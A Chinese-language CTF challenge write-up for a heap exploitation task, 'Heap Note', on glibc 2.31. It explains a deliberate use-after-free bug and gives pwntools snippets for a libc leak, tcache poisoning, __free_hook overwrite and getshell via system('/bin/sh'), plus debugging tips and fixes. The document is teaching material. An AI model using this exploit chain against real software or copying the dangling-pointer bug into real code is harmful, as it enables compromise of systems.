# 堆利用赛题设计：Heap Note

## ——从 UAF 到 getshell 的完整解析

---

## 1. 题目概述

### 1.1 题目信息

| 项目 | 内容 |
| --- | --- |
| 题名 | Heap Note v1.0 |
| 类型 | Pwn / Heap |
| 难度 | 中等 |
| 环境 | Ubuntu 20.04 x86_64，glibc 2.31 |
| 保护 | NX 开启，PIE 关闭，Canary 关闭，RELRO 部分开启 |
| 漏洞点 | Use-After-Free（UAF） |
| 利用目标 | 劫持 `__free_hook` 为 `system`，执行 `system("/bin/sh")` |

### 1.2 出题思路

堆利用的核心难点在于：**如何把一个"内存错误"转化为"任意地址写"**。

本题设计了一个经典的笔记管理系统，提供增、删、改、查四个功能。漏洞非常明确——`delete_note()` 中 `free()` 之后忘记把指针置 `NULL`，而 `edit_note()` 和 `show_note()` 仍然通过该悬垂指针读写内存，形成典型的 UAF。

选手需要完成一条完整的利用链：

```
UAF 读（unsorted bin leak）→ 计算 libc 基址
        ↓
UAF 写（tcache fd 投毒）→ 任意地址分配
        ↓
改写 __free_hook → system
        ↓
free("/bin/sh") → getshell
```

这条链覆盖了堆利用中最核心的三个知识点：**信息泄露、tcache 机制、hook 劫持**，适合作为堆利用的入门到进阶练习题。

### 1.3 为什么选择 glibc 2.31

glibc 2.34 起移除了 `__malloc_hook` / `__free_hook`，经典的 hook 劫持手段失效；glibc 2.32 起引入了 safe-linking，tcache/fastbin 的 `fd` 指针被编码，投毒前需要额外泄露堆地址。

本题固定使用 **Ubuntu 20.04（glibc 2.31）**，理由：

- `__free_hook` 仍可写，利用链简洁清晰，教学重点突出；
- tcache 无 safe-linking，`fd` 是裸地址，便于理解；
- 该版本是 CTF 堆题的事实标准环境，资料丰富，选手容易自学。

---

## 2. 程序逻辑与漏洞分析

### 2.1 数据结构

```c
#define MAX_NOTES 16
#define MAX_SIZE  0x1000

typedef struct {
    size_t size;   /* 请求大小，delete 后保留 */
    char  *ptr;    /* 用户区指针，delete 后不清零 */
} Note;

static Note notes[MAX_NOTES];   /* 全局数组，存放 16 个笔记 */
```

`notes` 是全局静态数组，每个元素记录一个笔记的用户区指针和请求大小。索引 0~15 由选手自由选择。

### 2.2 四个功能

| 功能 | 实现 | 关键点 |
| --- | --- | --- |
| Add | `malloc(size)` → `read(0, ptr, len)` | 检查 `notes[idx].ptr != NULL` 来阻止重复分配 |
| Delete | `free(notes[idx].ptr)` | **没有置 NULL** |
| Edit | `read(0, notes[idx].ptr, notes[idx].size)` | 可写已释放的 chunk |
| Show | `write(1, notes[idx].ptr, notes[idx].size)` | 可读已释放的 chunk |

注意 `show` 用的是 `write()` 而不是 `puts()`。`puts()` 遇到 `\0` 就停止，而 libc 地址（如 `0x00007fxxxxxxxxxx`）中间可能含有 `\0` 字节，会被截断；`write()` 按长度输出，能完整泄露指针。这是出题时刻意设计的"便利条件"，避免选手卡在输出格式上。

### 2.3 漏洞代码

```c
static void delete_note(void)
{
    int idx = (int)read_num("Index: ");
    ...
    free(notes[idx].ptr);
    /* BUG: 这里缺少 notes[idx].ptr = NULL; */
    puts("[+] Done");
}
```

`free()` 之后，`notes[idx].ptr` 仍然指向那块已经归还给分配器的内存。此后：

- `show(idx)` 会读出 chunk 上的元数据（fd / bk 指针），造成**信息泄露**；
- `edit(idx)` 会改写 chunk 上的元数据，造成**任意内存改写的前置条件**。

这就是典型的 **Use-After-Free**：程序在释放内存后继续使用悬垂指针。

### 2.4 为什么不能直接重新 Add

`add_note()` 开头检查 `notes[idx].ptr != NULL`。因为 UAF 指针没被清零，同一个索引无法再次 `add`。这看似是个限制，实际上把选手引导到正确路径上：**必须利用 UAF 的 edit/show，而不是重新分配同名笔记**。

---

## 3. 前置知识

### 3.1 chunk 基本结构

glibc 用 `malloc_chunk` 管理堆块：

```c
struct malloc_chunk {
    size_t      prev_size;   /* 前一个 chunk 的大小（仅前块空闲时有效） */
    size_t      size;        /* 本 chunk 大小，低 3 位是标志位 */
    struct malloc_chunk *fd; /* 仅空闲时存在：指向后一个空闲块 */
    struct malloc_chunk *bk; /* 仅空闲时存在：指向前一个空闲块 */
};
```

关键事实：**当用户区被释放后，其起始 16 字节被复用为 `fd` 和 `bk` 指针**（对于非 fastbin/tcache 的小块）。因此 UAF 读用户区开头，就能读到分配器的链表指针。

用户请求大小为 `N` 时，实际 chunk 大小为 `(N + 8 + 15) & ~15`。例如 `malloc(0x420)` 得到 chunk size `0x430`。

### 3.2 tcache（glibc 2.31）

tcache 是每线程缓存，共 64 个 bin，按 chunk size 索引：

```
index = (chunksize - 0x20) / 0x10
```

chunk size 从 `0x20` 到 `0x410`，即用户最大 `0x408`。每个 bin 是单向链表：

```c
typedef struct tcache_entry {
    struct tcache_entry *next;   /* 用户区偏移 0 —— 就是 fd */
    void *key;                   /* 用户区偏移 8 —— 指向 tcache 结构，用于检测 double free */
} tcache_entry;
```

`free()` 时：若 size 在 tcache 范围内且 bin 未满（默认 7 个），chunk 进入 tcache 链表头，`e->key = tcache`。

`malloc()` 时：若对应 bin 有货，直接取链表头：

```c
e = tcache->entries[idx];
tcache->entries[idx] = e->next;   /* next 就是用户区前 8 字节 */
--tcache->counts[idx];
e->key = NULL;
return e;
```

**关键洞察**：因为 `next` 就存放在用户区开头，而 UAF 的 `edit()` 能写用户区开头，所以选手可以改写 `next`，让下一次 `malloc` 返回任意地址——这就是 **tcache poisoning**。

glibc 2.31 有 double-free 检测：释放时若 `e->key == tcache`，会遍历链表检查该 chunk 是否已存在。但只要用 UAF 只改 `next`、不碰 `key`，检测就不会触发：释放时 `key` 仍是 `tcache`，遍历链表发现该 chunk 的确在链表中（在头部），就会报错吗？

仔细看 glibc 2.31 源码：

```c
if (__glibc_unlikely (e->key == tcache)) {
    tcache_entry *tmp;
    for (tmp = tcache->entries[tc_idx]; tmp; tmp = tmp->next)
        if (tmp == e)
            malloc_printerr ("free(): double free detected in tcache 2");
}
```

这个检测发生在**再次 free 同一个 chunk** 时。我们的利用并不再次 free 已释放的 chunk，而是用 UAF `edit` 改 `next` 后直接 `malloc`，所以不会触发该检测。而且 `edit` 只写 8 字节，`key` 字段（偏移 8）保持原值，不会破坏链表完整性。

### 3.3 unsorted bin 与 libc 泄露

当释放的 chunk 大于 tcache 上限（chunk size > 0x410）时，它会进入 **unsorted bin**（双向循环链表）。若 unsorted bin 中只有这一个 chunk，则：

```c
chunk->fd = chunk->bk = &main_arena->bins[0]
```

而 `main_arena` 是 libc 中的全局结构。于是 UAF 读 chunk 用户区前 8 字节，得到的就是 `main_arena + 0x68` 地址。

glibc 2.31 中：

```
main_arena 偏移 = __malloc_hook 偏移 + 0x10
unsorted bin fd = main_arena + 0x68
```

因此：

```
libc_base = leak - (__malloc_hook_offset + 0x10) - 0x68
```

得到 libc 基址后，就能算出 `__free_hook`、`system`、`/bin/sh` 的真实地址。

### 3.4 __free_hook

glibc 2.31 中 `free()` 的开头：

```c
void __libc_free(void *mem) {
    void (*hook)(void *, const void *) = atomic_forced_read(__free_hook);
    if (__builtin_expect(hook != NULL, 0)) {
        (*hook)(mem, RETURN_ADDRESS(0));
        return;
    }
    ...
}
```

如果把 `__free_hook` 改成 `system`，那么 `free(p)` 就等价于 `system(p)`。只要 `p` 指向以 `/bin/sh\0` 开头的字符串，即可 getshell。

---

## 4. 利用链详解

### 4.1 第一步：泄露 libc

**目标**：让一个大 chunk 进入 unsorted bin，再通过 UAF 读出它的 `fd`。

```python
add(0, 0x420, b'A' * 8)     # chunk size 0x430 > tcache 上限
add(1, 0x20,  b'G' * 8)     # guard chunk，防止 chunk 0 与 top chunk 合并
delete(0)                    # chunk 0 进入 unsorted bin
leak = u64(show(0).ljust(8, b'\x00'))
```

**堆布局变化**：

```
初始:   [chunk0 0x430][chunk1 0x30][top ...]
delete:  chunk0 进入 unsorted bin
         chunk0->fd = chunk0->bk = main_arena + 0x68
show(0): 读出 chunk0 用户区前 8 字节 = main_arena + 0x68
```

**为什么要 guard chunk**：如果 chunk 0 直接与 top chunk 相邻，`free()` 时会触发**向后合并**（consolidate），chunk 0 被并入 top chunk，不会进入 unsorted bin，也就没有 `fd/bk` 可泄露。用 chunk 1 隔开后，chunk 0 的前后都不是 top，才能留在 unsorted bin。

**计算 libc 基址**：

```python
main_arena_off = libc.sym['__malloc_hook'] + 0x10
libc_base = leak - main_arena_off - 0x68
```

校验方法：`libc_base & 0xfff == 0`（libc 映射必然页对齐）。若不成立，说明 libc 版本或偏移不对。

### 4.2 第二步：tcache 投毒

**目标**：把 `__free_hook` 的地址伪装成 tcache 链表节点，让 `malloc` 返回该地址，从而写入 `system`。

```python
add(2, 0x20, b'B' * 8)      # chunk2, size 0x30
add(3, 0x20, b'C' * 8)      # chunk3, size 0x30
delete(2)                    # tcache: chunk2 -> NULL, count=1
delete(3)                    # tcache: chunk3 -> chunk2 -> NULL, count=2
edit(3, p64(free_hook))      # 改写 chunk3->next = __free_hook
add(4, 0x20, p64(0))         # 取出 chunk3；tcache 头 = __free_hook, count=1
add(5, 0x20, p64(0))         # 取出 __free_hook 地址；count=0
edit(5, p64(system))         # __free_hook = system
```

**链表演变**：

```
delete(2):  entries[1] = chunk2,  chunk2->next = NULL,         count = 1
delete(3):  entries[1] = chunk3,  chunk3->next = chunk2,       count = 2
edit(3):    chunk3->next = __free_hook  (key 保持不变)
add(4):     返回 chunk3,  entries[1] = __free_hook,            count = 1
add(5):     返回 __free_hook, entries[1] = *(free_hook) = NULL, count = 0
edit(5):    *(free_hook) = system
```

**为什么需要两个 chunk**：tcache 的 `count` 字段控制 `malloc` 是否从 tcache 取块。如果只释放一个 chunk，投毒后 `count=1`，第一次 `malloc` 取走它后 `count=0`，第二次 `malloc` 就不会再从 tcache 取，也就拿不到 `__free_hook`。释放两个 chunk 让 `count=2`，才能连续分配两次拿到目标地址。

**为什么 `edit` 只写 8 字节**：`edit` 的输入长度由选手控制，写 8 字节刚好覆盖 `next` 字段，不会碰到偏移 8 的 `key` 字段。这样既完成了投毒，又不会破坏 tcache 的完整性检查。

**为什么 `add(5)` 写入 8 字节 0**：`tcache_get` 在返回目标地址时会执行 `e->key = NULL`，即向 `__free_hook + 8` 写 8 字节 0。此处 `__free_hook` 原本就是 NULL，写 0 无害；`add(5)` 自身也向 `__free_hook` 写入 8 字节 0 占位，随后 `edit(5)` 再覆盖为 `system`。

### 4.3 第三步：触发 getshell

```python
add(6, 0x20, b'/bin/sh\x00')
delete(6)
```

`free(chunk6)` 时，`__free_hook` 非 NULL，glibc 直接调用 `__free_hook(chunk6_user_ptr)`。因为 `__free_hook = system`，且 `chunk6` 用户区是 `/bin/sh\0`，等价于执行 `system("/bin/sh")`。

---

## 5. 调试指南

### 5.1 编译与基础检查

```bash
cd src
make
checksec --file=heap_note
```

预期输出：`NX enabled`, `No PIE`, `No canary found`, `Partial RELRO`。

### 5.2 关键断点

用 gdb + pwndbg 调试时，建议下以下断点：

```gdb
b free       # 观察每次释放后 chunk 的 fd/bk
b malloc     # 观察 tcache 链表变化
b edit_note  # 观察 UAF 写
b show_note  # 观察 UAF 读
```

在 `delete(0)` 后查看 chunk 0：

```gdb
x/4gx <chunk0_user_addr - 0x10>
```

应能看到 `fd` 和 `bk` 都是 `main_arena + 0x68` 形式地址。

在 `edit(3, p64(free_hook))` 后查看 tcache：

```gdb
p tcache->entries[1]
x/2gx <chunk3_user_addr>
```

应能看到 `chunk3->next == __free_hook`。

### 5.3 常见失败原因

| 现象 | 原因 | 解决 |
| --- | --- | --- |
| `libc base` 不是页对齐 | libc 版本不匹配 | 用题目提供的 libc，确认 Ubuntu 20.04 |
| `free(): double free detected in tcache 2` | 误改了 `key` 字段 | `edit` 只写 8 字节 |
| `malloc(): corrupted unsorted chunks` | guard chunk 缺失，chunk 被合并 | 保留 `add(1, 0x20)` |
| shell 起来但命令没输出 | 远程场景未交互 | 用 `p.interactive()`，或 `sendline('cat flag')` |

---

## 6. 完整 exp 解读

`exp/exp.py` 使用 pwntools 编写，结构如下：

1. **交互封装**：`add / delete / edit / show` 四个函数，按程序提示逐字段发送，避免 `read()` 与换行符残留问题。
2. **Step 1**：`add(0, 0x420)` + `add(1, 0x20)` + `delete(0)` + `show(0)` 泄露 libc。
3. **Step 2**：`add(2/3, 0x20)` + `delete(2/3)` + `edit(3, p64(free_hook))` + 两次 `add` + `edit(5, p64(system))` 劫持 hook。
4. **Step 3**：`add(6, b'/bin/sh\x00')` + `delete(6)` 触发 getshell。

运行方式：

```bash
cd exp
python3 exp.py                                    # 本地
python3 exp.py REMOTE HOST=127.0.0.1 PORT=9999    # 远程
```

---

## 7. 修复建议

从防御角度，本题的漏洞可以通过以下方式修复：

### 7.1 根本修复：释放后置 NULL

```c
free(notes[idx].ptr);
notes[idx].ptr = NULL;    /* 消除悬垂指针 */
notes[idx].size = 0;
```

这是最直接有效的修复，使 UAF 完全失效。

### 7.2 防御性编程

- 所有指针释放后立即置 `NULL`；
- `edit` / `show` 前检查指针有效性；
- 使用 `calloc` 或手动 `memset` 清零已释放内存（需注意性能）。

### 7.3 编译器与运行时防护

- 启用 `-fsanitize=address`（ASan）可在开发阶段捕获 UAF；
- glibc 的 `MALLOC_CHECK_=3`、`MALLOC_PERTURB_` 可增加利用难度；
- 升级到 glibc 2.34+（移除 hook）并启用 safe-linking，提高堆利用门槛。

### 7.4 现代 glibc 的启示

glibc 2.34 移除 `__free_hook`、2.32 引入 safe-linking，说明**依赖 hook 的利用链正在失效**。但对防守方而言，UAF 本身就是 bug，无论 libc 如何加固都应修复；对进攻方而言，需要转向 FSOP、`_IO_FILE` 攻击、large bin attack 等更高级技术。本题选择 glibc 2.31，正是为了让学习者先掌握"基础链条"，再进阶到现代利用技术。

---

## 8. 总结

本题通过一个简单的笔记程序，完整呈现了堆利用的经典思路：

```
悬垂指针 → 信息泄露 → 任意地址分配 → hook 劫持 → 代码执行
```

选手需要理解：

- chunk 释放后用户区被复用为链表指针（泄露与投毒的基础）；
- tcache 的 `next` 指针位置及 `malloc` 取块逻辑（投毒的原理）；
- `__free_hook` 的调用时机（getshell 的触发点）；
- guard chunk 防止合并、双 chunk 保证 count 等细节（利用稳定性的保障）。

这道题难度适中，既不会让初学者无从下手，又能覆盖堆利用的核心机制，适合作为课程实验 2B 的"出题"任务成果。

---

**附：文件清单**

| 路径 | 说明 |
| --- | --- |
| `src/heap_note.c` | 题目源码（含 UAF 漏洞） |
| `src/Makefile` | 编译脚本 |
| `exp/exp.py` | pwntools 利用脚本 |
| `writeup/Writeup.md` | 本文档（详细解析） |
| `README.md` | 题目说明与提交指南 |
| `docs/环境搭建.md` | WSL2 / Docker 环境配置 |
